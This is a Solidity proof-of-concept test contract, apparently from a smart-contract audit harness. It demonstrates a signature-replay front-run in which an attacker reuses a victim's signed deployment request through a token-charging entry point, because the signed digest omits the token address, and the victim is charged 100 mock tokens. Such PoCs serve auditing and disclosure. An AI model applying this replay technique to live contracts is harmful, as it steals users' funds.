// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L09b1_r2 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address constant ATTACKER = address(0xBAD);

    function _setup() private returns (address victim) {
        victim = vm.addr(VICTIM_PK);
        mockToken.mint(victim, 1000e18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        address victim = _setup();

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        // Victim signs a deployment request (intending the free
        // createProjectIDAndDeploymentRequestWithSig path).
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, "base64Proposal", "https://server"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker front-runs, reusing the same signature through the
        // token-paying entry point; the digest does not bind tokenAddress,
        // so the victim is charged the configured cost.
        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken),
            sig
        );

        assertEq(mockToken.balanceOf(victim), 900e18, "victim charged 100e18");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            100e18,
            "fee wallet received 100e18"
        );
    }
}

